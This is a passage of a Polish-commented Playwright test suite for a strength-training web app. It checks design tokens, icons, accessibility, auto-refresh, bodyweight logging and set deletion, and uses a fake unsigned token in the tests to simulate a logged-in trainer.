  const fit = await p.evaluate(() => { const v = document.querySelector('#fv-v'), c = document.querySelector('#fv-c').getBoundingClientRect(), r = v.getBoundingClientRect();
    return [Math.round(c.width / c.height * 100), Math.round(v.videoWidth / v.videoHeight * 100), c.x >= r.x - 1 && c.right <= r.right + 1 && c.y >= r.y - 1 && c.bottom <= r.bottom + 1]; });
  assert.equal(fit[0], fit[1]); assert.equal(fit[2], true);                              // płótno = obraz filmu w ramce
  // od początku: film staje na chwili rysunku i go pokazuje
  await p.evaluate(() => { const v = document.querySelector('#fv-v'); v.currentTime = 0; v.play(); });
  await p.waitForFunction(() => { const v = document.querySelector('#fv-v'); return v.paused && Math.abs(v.currentTime - 0.8) < 0.01; }, null, { timeout: 8000 });
  const px = await p.$eval('#fv-c', c => { const d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; let n = 0; for (let i = 3; i < d.length; i += 4) if (d[i]) n++; return n; });
  assert.ok(px > 200, 'rysunek widać: ' + px);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'film-rysunki-trenera.png') }); }
  // dalej gra (ten sam rysunek nie zatrzymuje drugi raz)
  await p.evaluate(() => document.querySelector('#fv-v').play());
  await p.waitForFunction(() => document.querySelector('#fv-v').currentTime > 1.1);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// Czytelność głównych ekranów (1.12, przegląd po #195, D6): kontrast tekstu wg WCAG 1.4.3, czcionki ≥ 12 px, cele ≥ 44 px, bez poziomego przewijania.
// KNOWN = znane wyjątki; lista tylko maleje (nowy problem przerywa test). Od PR 3 (wspólne części) pusta: wolne dni bez przezroczystości, puste ✓ w --olive.
const A11Y_KNOWN_APP = [];
// Skala liter (docs/wyglad.md): 12, 13, 15, 17, 22, 28, 40 px (tokeny --fs-1…--fs-7). Rozmiary spoza skali w stylach aplikacji
// zostały z czasów przed PR 3; przenosimy je przy zmianach ekranów. Liczba tylko maleje: po przeniesieniu zmniejsz FONT_POZA_SKALA.
const FONT_POZA_SKALA = 147;
test('skala liter: rozmiarów spoza skali w aplikacji nie przybywa', () => {
  const css = fs.readFileSync(path.join(WEB, 'app.css'), 'utf8');
  const all = [...css.matchAll(/(?:font-size:\s*|font:[^;}]*?\s)(\d+(?:\.\d+)?)px/g)].map(m => +m[1]);
  const off = all.filter(v => ![12, 13, 15, 17, 22, 28, 40].includes(v));
  assert.ok(off.length <= FONT_POZA_SKALA, `rozmiary spoza skali: ${off.length} > ${FONT_POZA_SKALA}; nowe style tylko z var(--fs-1…7), zegary to wyjątek opisany w docs/wyglad.md`);
  assert.ok(!off.some(v => v < 12 && v !== 11) && off.filter(v => v === 11).length <= 1, 'litery poniżej 12 px (wyjątek: kłódka 🔒 przy serii trenera)');
});

// Progi szerokości (PR 5 przeglądu po #195, docs/wyglad.md „Szerokości”): aplikacja, panel i para mają te same dwa progi,
// 768 px (tablet) i 1024 px (szeroki ekran); 399 px tylko dla małych telefonów. Nowy próg = najpierw zmiana w docs/wyglad.md.
test('progi szerokości: aplikacja, panel i para tylko 768 i 1024 px (plus 399 px dla małych telefonów)', () => {
  const ok = [399, 767, 768, 1023, 1024], bad = [];
  for (const f of fs.readdirSync(WEB).filter(f => /\.(html|js|css)$/.test(f))) {
    const src = fs.readFileSync(path.join(WEB, f), 'utf8');
    for (const m of src.matchAll(/\((?:max|min)-width:\s*(\d+(?:\.\d+)?)px\)/g)) if (!ok.includes(+m[1])) bad.push(f + ': ' + m[0]);
  }
  assert.deepEqual(bad, []);
});

// Porządki (PR 8 przeglądu po #195, K4 i K5): style stron są w osobnych plikach (app.css, trener.css, para.css), a warstwy (z-index)
// tylko przez skalę --z-* z tokens.css. Wyjątek: kopie kart w trybie skupienia (fxGhost w app.js) dostają 1–2, czyli pod --z-tresc.
test('warstwy i pliki stylów: bez <style> w stronach aplikacji, z-index tylko ze skali --z-* w tokens.css', () => {
  for (const [h, c] of [['index.html', 'app.css'], ['trener.html', 'trener.css'], ['para.html', 'para.css']]) {
    const html = fs.readFileSync(path.join(WEB, h), 'utf8');
    assert.doesNotMatch(html, /<style/, h + ': style w ' + c);
    assert.ok(html.indexOf('href="tokens.css"') > 0 && html.indexOf('href="tokens.css"') < html.indexOf('href="' + c + '"'), h + ': najpierw tokens.css, potem ' + c);
  }
  const tok = fs.readFileSync(path.join(WEB, 'tokens.css'), 'utf8');
  const Z = Object.fromEntries([...tok.matchAll(/(--z-[a-z]+):(\d+);/g)].map(m => [m[1], +m[2]]));
  assert.deepEqual(Object.values(Z), Object.values(Z).slice().sort((a, b) => a - b), 'skala warstw rośnie od dołu');
  const bad = [];
  for (const f of fs.readdirSync(WEB).filter(f => /\.(html|js|css)$/.test(f) && f !== 'tokens.css')) {
    const src = fs.readFileSync(path.join(WEB, f), 'utf8');
    for (const m of src.matchAll(/z-index:\s*([^;}"']+)/g)) {
      const v = m[1].trim(), names = [...v.matchAll(/var\((--z-[a-z]+)\)/g)].map(n => n[1]);
      if (!names.length || names.some(n => !(n in Z))) bad.push(f + ': z-index:' + v);
    }
    if (/zIndex/.test(src) && f !== 'app.js') bad.push(f + ': zIndex w skrypcie');
  }
  assert.deepEqual(bad, []);
});

// Czasy ruchu (8.12, docs/wyglad.md „Ruch”): przejścia i animacje tylko przez --t-1…--t-4 i krzywe --e-* z tokens.css,
// najdłuższy ruch 500 ms. Własny czas mają tylko sygnały (SYGNALY: drgnięcie, mignięcie, pulsowanie) i animacja otwarcia.
test('czasy ruchu: przejścia tylko przez --t-* z tokens.css, nic ponad 500 ms', () => {
  const SYGNALY = ['busy', 'due', 'flash', 'intro-safe', 'ladowanie', 'need', 'nudge', 'pop'];   // ladowanie = pas po szkicu ładowania panelu (pętla jak busy)
  const tok = fs.readFileSync(path.join(WEB, 'tokens.css'), 'utf8');
  const T = Object.fromEntries([...tok.matchAll(/(--t-\d):(\d+)ms;/g)].map(m => [m[1], +m[2]]));
  assert.deepEqual(Object.keys(T), ['--t-1', '--t-2', '--t-3', '--t-4']);
  assert.ok(Object.values(T).every(v => v <= 500), 'ruch najwyżej 500 ms');
  assert.ok(Object.values(T).every((v, i, a) => !i || v > a[i - 1]), 'czasy rosną od --t-1');
  for (const e of ['--e-out', '--e-in', '--e-io']) assert.match(tok, new RegExp(e + ':cubic-bezier\\('), e);
  const bad = [];
  for (const f of fs.readdirSync(WEB).filter(f => /\.(html|css)$/.test(f) && f !== 'tokens.css')) {
    const src = fs.readFileSync(path.join(WEB, f), 'utf8');
    for (const m of src.matchAll(/(transition|animation)(-duration)?:([^;}"]*)/g)) {
      const v = m[3].trim(), name = (v.match(/^[a-z][a-z-]*/) || [''])[0];
      if (!/\d(\.\d+)?m?s\b/.test(v) || (m[1] === 'animation' && SYGNALY.includes(name))) continue;
      bad.push(f + ': ' + m[0]);
    }
    for (const m of src.matchAll(/var\((--t-\d)\)/g)) if (!(m[1] in T)) bad.push(f + ': nieznany ' + m[1]);
  }
  const js = fs.readFileSync(path.join(WEB, 'app.js'), 'utf8');
  js.split('\n').forEach((l, i) => { if (/duration:\s*\d/.test(l) && !/delay: tm\./.test(l)) bad.push('app.js:' + (i + 1) + ' liczba zamiast ms(\'--t-…\')'); });
  for (const f of ['trener.js', 'para.js']) if (/duration:\s*\d/.test(fs.readFileSync(path.join(WEB, f), 'utf8'))) bad.push(f + ': duration liczbą');
  assert.deepEqual(bad, []);
});

// Jeden zestaw ikon (W4 przeglądu po #195): ikony tylko z web/ikony.js przez ik('nazwa'). Test pilnuje, żeby w szablonach
// nie wracały znaki, które zestaw zastąpił, a każda użyta nazwa była w zestawie. rys.js (narzędzia rysowania) poza testem.
test('ikony: jeden zestaw w web/ikony.js, bez dawnych znaków w szablonach', () => {
  const ik = require(path.join(WEB, 'ikony.js'));
  assert.ok(ik.names.length >= 40, 'zestaw ikon');
  const svg = ik('edit');
  assert.match(svg, /^<svg class="ik" viewBox="0 0 24 24" aria-hidden="true" focusable="false"/);
  assert.match(ik('trash', 'x'), /class="ik x"/);
  assert.throws(() => ik('nie-ma'), /nie ma ikony/);
  const BAN = /[✎⏱＋⇣⛓🔒👁☰↺▦⧉⇄⛶↶↷↩↻⇅↗⇆▣⋮❚Ⅱ✦⚠⚙⇪⤢⟲⇩✉📂♪▴■★▭▥▶◀]/u, bad = [], miss = [];
  for (const f of ['app.js', 'trener.js', 'para.js', 'index.html', 'trener.html', 'para.html', 'pomoc.json', 'pomoc-trener.json']) {
    const src = fs.readFileSync(path.join(WEB, f), 'utf8');
    src.split('\n').forEach((l, i) => {
      const t = l.trim();
      if (/^(\/\/|\/\*|\*|<!--)/.test(t)) return;
      const c = l.replace(/\s\/\/\s.*$/, '').replace(/\/\*.*?\*\//g, '').replace(/<!--.*?-->/g, ''), m = c.match(BAN);
      if (m) bad.push(f + ':' + (i + 1) + ' ' + m[0]);
    });
    for (const m of src.matchAll(/\bik\('([a-z0-9]+)'/g)) if (!ik.names.includes(m[1])) miss.push(f + ': ' + m[1]);
    for (const m of src.matchAll(/<svg class="ik[^]*?<\/svg>/g)) if (!ik.names.some(n => ik(n) === m[0])) miss.push(f + ': ikona wpisana w HTML inna niż w ikony.js');   // kopie w index.html
    if (/\.html$/.test(f)) assert.ok(src.indexOf('src="ikony.js"') > 0 && src.indexOf('src="ikony.js"') < src.indexOf('src="' + f.replace('index', 'app').replace('.html', '.js') + '"'), f + ': ikony.js przed skryptem strony');
  }
  assert.deepEqual(bad, [], 'dawne znaki zamiast ikon');
  assert.deepEqual(miss, [], 'nazwy spoza zestawu');
  assert.match(fs.readFileSync(path.join(WEB, 'sw.js'), 'utf8'), /'ikony\.js'/, 'ikony.js w SHELL');
  const styl = fs.readFileSync(path.join(WEB, 'styl.html'), 'utf8'), figs = [...styl.matchAll(/<figure>(<svg[^]*?<\/svg>)<figcaption>([a-z0-9]+)<\/figcaption>/g)];
  assert.deepEqual(figs.map(m => m[2]), ik.names, 'styl.html: wszystkie ikony zestawu');
  for (const m of figs) assert.equal(m[1], ik(m[2]), 'styl.html: ikona ' + m[2] + ' jak w ikony.js');
});

// Mail i karty w Claude nie wczytują tokens.css (mail nie zna zmiennych CSS, karta MCP jest w obcym oknie), więc mają wpisane wartości.
// Ten test pilnuje, żeby to były te same kolory co w aplikacji (P5 przeglądu po #195): zmiana palety = tokens.css, Mail.gs i mcp/src/ui.js.
test('kolory maila i kart w Claude = tokeny aplikacji (jasny i ciemny)', () => {
  const tok = fs.readFileSync(path.join(WEB, 'tokens.css'), 'utf8');
  const vars = src => Object.fromEntries([...src.matchAll(/(--[a-z0-9-]+):\s*(#[0-9a-f]{6})/gi)].map(m => [m[1], m[2].toLowerCase()]));
  const i = tok.indexOf('@media (prefers-color-scheme: dark)'), L = vars(tok.slice(0, i)), D = Object.assign({}, L, vars(tok.slice(i)));
  const mail = fs.readFileSync(path.join(__dirname, '..', 'apps-script', 'Mail.gs'), 'utf8');
  const C = Object.fromEntries([...mail.match(/const MAIL_C = \{([^}]*)\}/)[1].matchAll(/(\w+): '(#[0-9a-f]{6})'/gi)].map(m => [m[1], m[2].toLowerCase()]));
  const MAP = { bg: '--bg', card: '--surface', ink: '--ink', ink2: '--ink-2', muted: '--muted', olive: '--olive', line: '--line', cta: '--accent', onCta: '--on-accent',
    brand: '--intro-bg', brandAcc: '--intro-acc', brandInk: '--intro-ink', A: '--primary', onA: '--on-primary' };
  assert.deepEqual(Object.keys(C).sort(), Object.keys(MAP).sort(), 'MAIL_C: każdy kolor ma swój token');
  for (const [k, t] of Object.entries(MAP)) assert.equal(C[k], L[t], 'MAIL_C.' + k + ' = ' + t);
  const ui = fs.readFileSync(path.join(__dirname, '..', 'mcp', 'src', 'ui.js'), 'utf8');
  const root = ui.slice(ui.indexOf(':root{'), ui.indexOf('@media (prefers-color-scheme:dark)')), dark = ui.slice(ui.indexOf(':root[data-theme=dark]'));
  const UI = { '--ac': '--accent', '--on-ac': '--on-accent', '--ok': '--ok', '--warn': '--warn', '--bad': '--bad' };
  for (const [k, t] of Object.entries(UI)) {
    assert.equal(vars(root)[k], L[t], 'karta w Claude, jasny: ' + k + ' = ' + t);
    assert.equal(vars(dark)[k], D[t], 'karta w Claude, ciemny: ' + k + ' = ' + t);
  }
  const KC = JSON.parse(ui.match(/var KC = (\[[^\]]*\])/)[1].replace(/'/g, '"'));
  assert.deepEqual(KC, [0, 1, 2, 3, 4, 5, 6, 7].map(n => L['--k' + n]), 'kolory klientów w kartach = --k0…--k7');
});

// Strona wzorów (web/styl.html, PR 3 przeglądu po #195) ma kopię reguł przycisków: ten test pilnuje, żeby wyglądały jak w aplikacji.
test('styl.html = aplikacja: przycisk główny, zwykły i cichy wyglądają tak samo (jasny i ciemny)', { timeout: 60000 }, async () => {
  const PROPS = ['fontFamily', 'fontSize', 'fontWeight', 'textTransform', 'letterSpacing', 'borderTopStyle', 'borderTopWidth', 'borderTopColor', 'backgroundColor', 'color', 'borderTopLeftRadius', 'minHeight'];
  const look = (p, sel) => p.$eval(sel, (e, props) => { const cs = getComputedStyle(e); return Object.fromEntries(props.map(k => [k, cs[k]])); }, PROPS);
  for (const scheme of ['light', 'dark']) {
    const { ctx, p } = await page([], false, { scheme });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
    // Trening ma od 5.12 wygląd kajetu (body.zs: obłe przyciski, docs/wyglad.md „Kajet (aplikacja klienta)”); styl.html „Przyciski” pokazuje podstawę
    assert.equal((await look(p, '.adds .ghost')).borderTopLeftRadius, '22px', 'kajet: przycisk cichy obły');
    await p.evaluate(() => document.body.classList.remove('zs'));
    const app = { main: await look(p, '#td-go'), quiet: await look(p, '.adds .ghost') };
    await p.evaluate(() => document.body.classList.add('zs'));
    await p.click('#nav [data-tab="plan"]'); await p.waitForSelector('.uact .btn:not(.go)');
    await p.evaluate(() => document.body.classList.remove('zs'));   // Plan też w kajecie (karteczki); styl.html „Przyciski” = podstawa
    app.std = await look(p, '.uact .btn:not(.go)');
    await p.goto(base + 'styl.html'); await p.waitForSelector('#s-main');
    assert.deepEqual(await look(p, '#s-main'), app.main, scheme + ': przycisk główny');
    assert.deepEqual(await look(p, '#s-std'), app.std, scheme + ': przycisk zwykły');
    assert.deepEqual(await look(p, '#s-quiet'), app.quiet, scheme + ': przycisk cichy');
    assert.equal(app.main.textTransform, 'uppercase'); assert.equal(app.std.textTransform, 'none', 'wersaliki tylko w przycisku głównym');
    await ctx.close();
  }
});

test('Czytelność aplikacji: Trening, Dyspozycja, Plan, Postęp, Trener (PROSTY i PRO, jasny i ciemny, telefon i iPad)', { timeout: 240000 }, async () => {
  const { probe, unknown } = require('./a11y');
  const bad = [];
  for (const [vp, w, h] of [['tel', 390, 844], ['ipad', 820, 1180]]) for (const scheme of ['light', 'dark']) for (const [mode, data] of [['PROSTY', DATA], ['PRO', PLANNED]]) {
    const { ctx, p } = await page([], false, { scheme, data });
    await p.setViewportSize({ width: w, height: h });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
    for (const tab of ['trening', 'dysp', 'plan', 'postep', 'trener']) {
      await p.click(`#nav [data-tab="${tab}"]`); await p.waitForTimeout(150);
      unknown(await probe(p), A11Y_KNOWN_APP).forEach(x => bad.push(`${vp} ${scheme} ${mode} ${tab} · ${x}`));
    }
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  if (process.env.A11Y_DUMP) fs.writeFileSync(process.env.A11Y_DUMP, [...new Set(bad)].join('\n'));   // pełna lista do przejrzenia
  assert.deepEqual([...new Set(bad)], []);
});

test('Czytelność „Prowadź” (bursztynowy pasek): Trening, Plan, Postęp (jasny i ciemny, telefon i iPad)', { timeout: 120000 }, async () => {
  const { probe, unknown } = require('./a11y');
  const data = Object.assign({}, PLANNED, { cfg: Object.assign({}, PLANNED.cfg, { live: true, simple: false, edit: true, own: true }) });
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const bad = [];
  for (const [vp, w, h] of [['tel', 390, 844], ['ipad', 820, 1180]]) for (const scheme of ['light', 'dark']) {
    const { ctx, p } = await page([], false, { scheme, data });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
    await p.setViewportSize({ width: w, height: h });
    await p.goto(base + '?prowadz=robert&j=2%7CT1'); await p.waitForSelector('body.live .set');
    assert.equal(await p.isVisible('header .stats b'), true, 'liczby w pasku „Prowadź” są na ekranie');
    for (const tab of ['trening', 'plan', 'postep']) {
      await p.click(`#nav [data-tab="${tab}"]`); await p.waitForTimeout(150);
      unknown(await probe(p), A11Y_KNOWN_APP).forEach(x => bad.push(`${vp} ${scheme} ${tab} · ${x}`));
    }
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  assert.deepEqual([...new Set(bad)], []);
});

test('samo odświeżanie: „Prowadź” co 20 s (nie przy wpisywaniu), własny trening klienta z „zmień plan”, „⋯ → Odśwież dane”', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, kg, reps) => ({ week: 1, day: 'W2', title: 'Własny', date: day(0), order, name, prio: 'A', sets: 4, reps, pct: null, kg, rpe: '', note: '', extra: 0, drop: 0, block: '', own: true });
  const LD = { cfg: { name: 'Hania', pain: false, simple: false, extra: 0, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(1, 'Lunge', '', '26'), ex(2, 'Step-up', 12, '20')],
    logs: [{ id: 'hania|1|W2|1|1', tydzien: 1, jednostka: 'W2', data: day(0), nr_cw: 1, cwiczenie: 'Lunge', seria: 1, kg: '', powt: 26, rpe: 7, wykonane: 'TAK', typ: '', zapisano: day(0) + 'T07:00:00.000Z' }],
    sessions: [] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const calls = []; const { ctx, p } = await page(calls, false, { data: LD, ar: true });
  await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); localStorage.setItem('fx_L_hania', '0'); } catch (e) {} }, JWT);   // cała lista
  await p.clock.install();
  await p.goto(base + '?prowadz=hania&j=1%7CW2'); await p.waitForSelector('.set[data-o="2"]');
  const gd = () => calls.filter(c => c.fn === 'getData').length;
  // własny trening klienta: trener w „Prowadź” zmienia plan (bez „kolejnych tygodni”)
  assert.ok(await p.$('[data-tplan="2"]'), 'zmień plan we własnym treningu');
  await p.click('[data-tplan="2"]'); await p.waitForSelector('#tp-ok');
  assert.equal(await p.$('#tp-next'), null);
  await p.click('#sheet [data-close]');
  // nic nie robisz → po 20 s świeże dane
  const n0 = gd();
  await p.clock.fastForward(26000); await p.clock.runFor(6000);
  await callsOf(calls, 'getData', n0 + 1);
  // wpisana, a niezapisana liczba w serii → bez przerysowania (wpis zostaje)
  const n1 = gd();
  await p.fill('.set[data-o="2"][data-s="2"] .kg', '14'); await p.evaluate(() => document.activeElement.blur());
  await p.clock.fastForward(40000); await p.clock.runFor(6000);
  assert.equal(gd(), n1);
  assert.equal(await p.inputValue('.set[data-o="2"][data-s="2"] .kg'), '14');
  // ręcznie: „⋯ → Odśwież dane”
  await p.fill('.set[data-o="2"][data-s="2"] .kg', '');
  await p.click('#umore'); await p.click('#u-ref');
  await callsOf(calls, 'getData', n1 + 1);
  await ctx.close();
});

test('Masa ciała (4.12): plan bez kg → „BW” z ostatniego razu albo z „⋯ → Masa ciała (BW)”, zapisane serie dostają BW', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, kg) => ({ week: 13, day: 'T1', title: 'Góra', date: day(0), order, name, prio: 'B', sets: 3, reps: '10', pct: null, kg, rpe: '', note: '', extra: 1, drop: 0, block: 'B2' });
  const lg = (w, order, name, s, kg) => ({ id: 'ania|' + w + '|T1|' + order + '|' + s, tydzien: w, jednostka: 'T1', data: day(w === 13 ? 0 : -7), nr_cw: order, cwiczenie: name, seria: s, kg, powt: 10, rpe: 7, wykonane: 'TAK', typ: '', zapisano: day(w === 13 ? 0 : -7) + 'T07:00:00.000Z' });
  const D = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE' },
    plan: [ex(1, 'Dips', ''), ex(2, 'Pompki', ''), ex(3, 'Wyciskanie', 60), ex(4, 'Bulgarian Split Squat', ''), { ...ex(5, 'Band pull-apart', ''), prio: 'K' }],
    logs: [lg(12, 1, 'Dips', 1, 'BW'), lg(12, 2, 'Pompki', 1, 10), lg(13, 2, 'Pompki', 1, ''), lg(12, 4, 'Bulgarian Split Squat', 1, '')], sessions: [] };
  const calls = []; const { ctx, p } = await page(calls, false, { data: D });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="2"]');
  if (await p.$('#fx')) await p.click('#fx-list');                                         // cała lista (przycisk w pasku kroków; w „⋯” tylko włączenie trybu skupienia)
  const ph = sel => p.$eval(sel + ' .kg', i => i.placeholder);
  assert.equal(await ph('.set[data-o="1"][data-s="1"]'), 'BW', 'ostatnio BW → podpowiedź BW');
  assert.equal(await ph('.set[data-o="2"][data-s="2"]'), 'kg', 'ostatnio z kg (kamizelka) → kg');
  assert.equal(await ph('.set[data-o="4"][data-s="1"]'), 'BW', '5.12: plan bez kg, historia bez kg → domyślnie BW');
  assert.equal(await ph('.set[data-o="5"][data-s="1"]'), 'kg', 'korekcyjne K bez BW');
  // wyciskanie z kg w planie: bez przełącznika; pompki: „Masa ciała (BW)”, dipy: „Z ciężarem (kg)”
  await p.click('[data-more="3"]'); assert.equal(await p.$('[data-mbw]'), null); await p.click('#sheet [data-close]');
  await p.click('[data-more="1"]'); assert.equal(await p.getAttribute('[data-mbw]', 'data-mbw'), 'off'); await p.click('#sheet [data-close]');
  await p.click('[data-more="2"]'); assert.equal(await p.getAttribute('[data-mbw]', 'data-mbw'), 'on');
  const n0 = calls.filter(c => c.fn === 'logSet').length;
  await p.click('[data-mbw]');
  const s = await callsOf(calls, 'logSet', n0 + 1);
  assert.deepEqual((({ order, set, kg }) => ({ order, set, kg }))(s[s.length - 1]), { order: 2, set: 1, kg: 'BW' }, 'zapisana seria z pustym kg → BW');
  assert.equal(await ph('.set[data-o="2"][data-s="2"]'), 'BW');
  assert.equal(await p.evaluate(() => localStorage.getItem('bw_kabc')), '{"pompki":1}');
  // ✓ na pustym polu zapisuje BW
  await p.click('.set[data-o="2"][data-s="2"] .ok');
  const s2 = await callsOf(calls, 'logSet', n0 + 2);
  assert.equal(s2[s2.length - 1].kg, 'BW');
  // wybór zostaje po przeładowaniu
  await p.reload(); await p.waitForSelector('.set[data-o="2"]');
  if (await p.$('#fx:not([hidden])')) await p.click('#fx-list');
  assert.equal(await ph('.set[data-o="2"][data-s="3"]'), 'BW');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// przełożenie kartki (5.12): zmiana zakładki w dolnym menu idzie przez View Transitions, kierunek wg kolejności w menu (f dalej, b wstecz);
// po animacji znacznik znika; przy ograniczeniu ruchu bez animacji i bez znacznika
test('Dolne menu: przełożenie kartki w obie strony, bez ruchu przy reduced-motion', async () => {
  for (const motion of [true, false]) {
    const { ctx, p } = await page([], false, { motion });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('#nav [data-tab="plan"]');
    await p.evaluate(() => { window.FLIPS = []; new MutationObserver(() => { const f = document.documentElement.dataset.flip; if (f) window.FLIPS.push(f); })
      .observe(document.documentElement, { attributes: true, attributeFilter: ['data-flip'] }); });
    await p.click('#nav [data-tab="postep"]'); await p.waitForSelector('#nav [data-tab="postep"][aria-current="page"]');
    await p.waitForFunction(() => !document.documentElement.dataset.flip);
    await p.click('#nav [data-tab="trening"]'); await p.waitForSelector('#nav [data-tab="trening"][aria-current="page"]');
    await p.waitForFunction(() => !document.documentElement.dataset.flip);
    assert.deepEqual(await p.evaluate(() => window.FLIPS), motion ? ['f', 'b'] : []);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

// czytnik ekranu (6.12, przegląd dostępności W8–W13): komunikaty czytane na głos, fokus wraca po oknie, etykiety od widocznego napisu
test('Czytnik ekranu: komunikat w #say, fokus wraca na „⋯” po zamknięciu okna, etykiety dni i oceny zaczynają się od widocznego napisu', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  assert.equal(await p.getAttribute('#say', 'role'), 'status');
  await p.evaluate(() => toast('Zapisano'));
  await p.waitForFunction(() => document.querySelector('#say').textContent === 'Zapisano');
  await p.focus('#umore'); await p.click('#umore'); await p.waitForSelector('#sheet:not([hidden])');
  await p.click('#sheet [data-close]'); await p.waitForSelector('#sheet', { state: 'hidden' });
  assert.equal(await p.evaluate(() => document.activeElement.id), 'umore');
  const bad = await p.$$eval('.wk-d, .set .ef, .set .lt', bs => bs.map(b => [b.textContent.replace(/\s+/g, ' ').trim(), b.getAttribute('aria-label')])
    .filter(([t, l]) => t && !l.toLowerCase().startsWith(t.split(' ').slice(0, 2).join(' ').toLowerCase())));
  assert.deepEqual(bad, []);
  assert.equal(await p.$('.wl-dots:not([role])'), null);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Popraw albo usuń serie (15.12): kosz przy serii z planu, ostatnia = skrócenie „skrócone do 4 z 5 serii”, wcześniejsza = sam zapis', async () => {
  const day = dayRel(0);
  for (const [simple, scheme] of [[false, 'light'], [true, 'dark']]) {
    const LD = { cfg: { name: 'Ola', pain: true, simple, extra: 1, scale: 'RPE' },
      plan: [{ week: 15, day: 'S1', title: 'Siła', date: day, order: 1, name: 'Front Squat', prio: 'A', sets: 5, reps: '3', pct: null, kg: 140, rpe: 8, note: '', extra: 0, drop: 0, block: 'B3' },
        { week: 15, day: 'S1', title: 'Siła', date: day, order: 2, name: 'Wykroki', prio: 'B', sets: 3, reps: '8', pct: null, kg: 20, rpe: '', note: '', extra: 1, drop: 0, block: 'B3' }],
      logs: [1, 2, 3, 4, 5].map(s => ({ id: 'ola|15|S1|1|' + s, tydzien: 15, jednostka: 'S1', data: day, nr_cw: 1, cwiczenie: 'Front Squat', seria: s,
        kg: s === 5 ? 157.5 : 140, powt: 3, rpe: s === 5 ? '' : 8, wykonane: 'TAK', typ: s === 5 ? 'FAIL' : '', zapisano: day + 'T07:0' + s + ':00.000Z' })),
      sessions: [] };
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, scheme });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"][data-s="5"]', { state: 'attached' });
    if (await p.$('#fx')) await p.click('#fx-list');
    await p.click('[data-more="1"]');
    assert.match(await p.textContent('#sheet [data-mfix]'), /Popraw albo usuń serie/);
    await p.click('[data-mfix]'); await p.waitForSelector('.card.fix[data-card="1"] .del.fdel');
    assert.equal(await p.$$eval('.card.fix .set[data-k="p"] .del.fdel', a => a.length), 5);   // każda zapisana seria z planu
    const shot = n => { if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); return p.screenshot({ path: path.join(SCREENS, 'usun-serie-' + n + '-' + (simple ? 'prosty' : 'pro') + '-' + scheme + '.png') }); } };
    await p.$eval('.card.fix .fixb', e => e.scrollIntoView({ block: 'start' })); await p.evaluate(() => scrollBy(0, -70));
    await shot('1-tryb');
    await p.click('.set[data-o="1"][data-s="5"] .del'); assert.equal(await p.textContent('.set[data-o="1"][data-s="5"] .del'), 'usuń?');
    await shot('2-usun');
    await p.click('.set[data-o="1"][data-s="5"] .del');
    const del = (await callsOf(calls, 'deleteSet', 1))[0], sk = (await callsOf(calls, 'logSet', 1)).find(x => String(x.set) === '0');
    assert.deepEqual([del.order, String(del.set)], [1, '5']);
    assert.deepEqual([sk.typ, sk.note, sk.done], ['SKIP', 'skrócone do 4 z 5 serii', false]);
    await p.waitForSelector('.card.fix[data-card="1"]');                                     // tryb poprawek zostaje po przerysowaniu
    assert.equal(await p.$('.set[data-o="1"][data-s="5"]'), null);
    assert.equal(await p.$$eval('.set[data-o="1"][data-k="p"]', a => a.length), 4);
    await p.$eval('.card.fix .fixb', e => e.scrollIntoView({ block: 'start' })); await p.evaluate(() => scrollBy(0, -70));
    await shot('3-po');
    // wcześniejsza seria: tylko zapis znika, wiersz zostaje pusty
    await p.click('.set[data-o="1"][data-s="2"] .del'); await p.click('.set[data-o="1"][data-s="2"] .del');
    const d2 = (await callsOf(calls, 'deleteSet', 2))[1];
    assert.equal(String(d2.set), '2');
    assert.equal(await p.$eval('.set[data-o="1"][data-s="2"]', r => r.dataset.st), '');
    assert.equal(calls.filter(c => c.fn === 'logSet' && String(c.args[0].set) === '0').length, 1);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

// przegląd 25.12, PR 1 (docs/zmiany/2026-12-25-przeglad-pr1-dane.md)
const P1 = (o) => Object.assign({ week: 2, day: 'T1', title: 'Siła', date: dayRel(0), prio: 'A', sets: 2, reps: '5', pct: null, kg: 100, rpe: 8, note: '', extra: 1, drop: 0, block: 'B1' }, o);
const P1L = (w, o, name, s, kg) => ({ id: 'ola|' + w + '|T1|' + o + '|' + s, tydzien: w, jednostka: 'T1', data: dayRel(-7), nr_cw: o, cwiczenie: name, seria: s, kg, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: dayRel(-7) + 'T10:00:00.000Z' });

test('Postęp i „Ostatnio” widzą trening zaraz po „Gotowe”, bez pobierania danych i po ponownym otwarciu bez sieci', async () => {
